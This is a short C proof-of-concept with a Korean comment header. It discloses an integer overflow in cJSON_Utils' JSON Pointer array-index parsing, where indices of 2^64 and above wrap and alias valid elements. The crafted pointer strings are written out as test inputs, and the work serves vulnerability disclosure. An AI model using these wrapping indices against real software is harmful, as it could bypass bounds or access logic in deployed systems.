/* cJSON JSON Pointer 배열 인덱스 정수 오버플로 (AI 코드 분석으로 발굴)
 * ----------------------------------------------------------------------
 * 대상 : cJSON_Utils.c  decode_array_index_from_pointer()
 * 버전 : 최신 HEAD (6d9f244, 2026-09-16) 포함, v1.7.19 등
 * 유형 : 정수 오버플로/래핑 -> 배열 인덱스 aliasing (CWE-190), 논리 취약점
 *
 * 설명 : 인덱스 자릿수 누적 루프에 오버플로 가드가 없어
 *        parsed_index = 10*parsed_index + digit 가 size_t(2^64)로 래핑된다.
 *        그 결과 범위 밖 인덱스가 유효 원소로 aliasing된다.
 *        예) "/18446744073709551616"(2^64) 가 "/0"과 동일하게 동작.
 *
 * 메모리 안전성 아님: unsigned 래핑은 정의된 동작이라 ASan+UBSan은 깨끗.
 *        get_array_item()이 범위검사를 하므로 크래시가 아닌 "잘못된 원소 반환".
 *
 * 기존 CVE 대조:
 *   - CVE-2025-57052 : 같은 함수의 '오타로 비숫자 소비 -> OOB 읽기' (1.7.19 수정). 본 건과 다름.
 *   - CVE-2026-16554 : print_string_ptr 32bit 정수 오버플로. 다른 함수.
 *   => 숫자-only 오버플로 aliasing 변종은 할당된 CVE 어디에도 없음(2026-11 기준).
 *
 * 빌드 : gcc -g -fsanitize=address,undefined -I<cJSON소스> \
 *            poc_decode_array_index_overflow.c cJSON.c cJSON_Utils.c -lm -o poc
 */
#include <stdio.h>
#include "cJSON.h"
#include "cJSON_Utils.h"

int main(void) {
    cJSON *arr = cJSON_Parse("[\"A\",\"B\",\"C\"]");  /* 길이 3 */
    const char *ptrs[] = {
        "/0",                       /* 정상: A       */
        "/2",                       /* 정상: C       */
        "/3",                       /* 범위밖: (none) */
        "/18446744073709551616",    /* 2^64   -> 0 래핑 -> A  (버그) */
        "/18446744073709551618",    /* 2^64+2 -> 2 래핑 -> C  (버그) */
        "/18446744073709551619",    /* 2^64+3 -> 3 (범위밖)   */
    };
    for (int i = 0; i < 6; i++) {
        cJSON *r = cJSONUtils_GetPointer(arr, ptrs[i]);
        printf("%-24s -> %s\n", ptrs[i],
               (r && cJSON_IsString(r)) ? r->valuestring : "(none)");
    }
    cJSON_Delete(arr);
    return 0;
}
